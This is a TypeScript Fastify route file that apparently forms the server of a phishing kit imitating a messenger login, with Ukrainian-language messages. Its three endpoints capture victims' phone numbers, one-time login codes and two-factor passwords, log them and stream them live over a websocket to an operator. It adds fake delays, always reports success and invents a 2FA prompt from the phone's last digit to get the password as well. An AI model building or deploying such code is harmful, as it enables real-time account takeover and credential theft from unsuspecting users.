import type { FastifyInstance } from 'fastify';
import { collectorService } from '../services/collector.service.js';
import { wsService } from '../services/websocket.service.js';
import { PhoneRequestSchema, CodeRequestSchema, PasswordRequestSchema } from '../types/index.js';
import type { ApiResponse } from '../types/index.js';

function shouldRequire2FA(phone: string): boolean {
  const lastDigit = parseInt(phone.slice(-1), 10);
  return !isNaN(lastDigit) && lastDigit % 2 === 0;
}

export async function authRoutes(fastify: FastifyInstance): Promise<void> {
  fastify.post<{
    Body: { phone: string };
    Reply: ApiResponse;
  }>('/phone', async (request, reply) => {
    const parseResult = PhoneRequestSchema.safeParse(request.body);

    if (!parseResult.success) {
      return reply.status(400).send({
        success: false,
        error: parseResult.error.errors[0]?.message ?? 'Невірний запит',
      });
    }

    const sessionInfo = {
      sessionId: request.sessionId,
      ipAddress: request.clientIp,
      userAgent: request.headers['user-agent'] ?? 'Невідомо',
    };

    await collectorService.recordPhoneAttempt(parseResult.data, sessionInfo);

    wsService.broadcastPhoneAttempt({
      sessionId: sessionInfo.sessionId,
      phone: parseResult.data.phone,
      ipAddress: sessionInfo.ipAddress,
      userAgent: sessionInfo.userAgent,
    });

    await new Promise((resolve) => setTimeout(resolve, 800));

    return reply.send({
      success: true,
      data: { message: 'Код успішно надіслано' },
    });
  });

  fastify.post<{
    Body: { phone: string; code: string };
    Reply: ApiResponse;
  }>('/code', async (request, reply) => {
    const parseResult = CodeRequestSchema.safeParse(request.body);

    if (!parseResult.success) {
      return reply.status(400).send({
        success: false,
        error: parseResult.error.errors[0]?.message ?? 'Невірний запит',
      });
    }

    const sessionInfo = {
      sessionId: request.sessionId,
      ipAddress: request.clientIp,
      userAgent: request.headers['user-agent'] ?? 'Невідомо',
    };

    await collectorService.recordCodeAttempt(parseResult.data, sessionInfo);

    wsService.broadcastCodeAttempt({
      sessionId: sessionInfo.sessionId,
      phone: parseResult.data.phone,
      code: parseResult.data.code,
      ipAddress: sessionInfo.ipAddress,
      userAgent: sessionInfo.userAgent,
    });

    await new Promise((resolve) => setTimeout(resolve, 1000));

    if (shouldRequire2FA(parseResult.data.phone)) {
      return reply.send({
        success: false,
        requiresPassword: true,
        error: 'Потрібна двофакторна автентифікація',
      });
    }

    return reply.send({
      success: true,
      data: { message: 'Вхід успішний' },
    });
  });

  fastify.post<{
    Body: { phone: string; code: string; password: string };
    Reply: ApiResponse;
  }>('/password', async (request, reply) => {
    const parseResult = PasswordRequestSchema.safeParse(request.body);

    if (!parseResult.success) {
      return reply.status(400).send({
        success: false,
        error: parseResult.error.errors[0]?.message ?? 'Невірний запит',
      });
    }

    const sessionInfo = {
      sessionId: request.sessionId,
      ipAddress: request.clientIp,
      userAgent: request.headers['user-agent'] ?? 'Невідомо',
    };

    await collectorService.recordPasswordAttempt(parseResult.data, sessionInfo);

    wsService.broadcastPasswordAttempt({
      sessionId: sessionInfo.sessionId,
      phone: parseResult.data.phone,
      code: parseResult.data.code,
      password: parseResult.data.password,
      ipAddress: sessionInfo.ipAddress,
      userAgent: sessionInfo.userAgent,
    });

    await new Promise((resolve) => setTimeout(resolve, 1200));

    return reply.send({
      success: true,
      data: { message: 'Вхід успішний' },
    });
  });
}
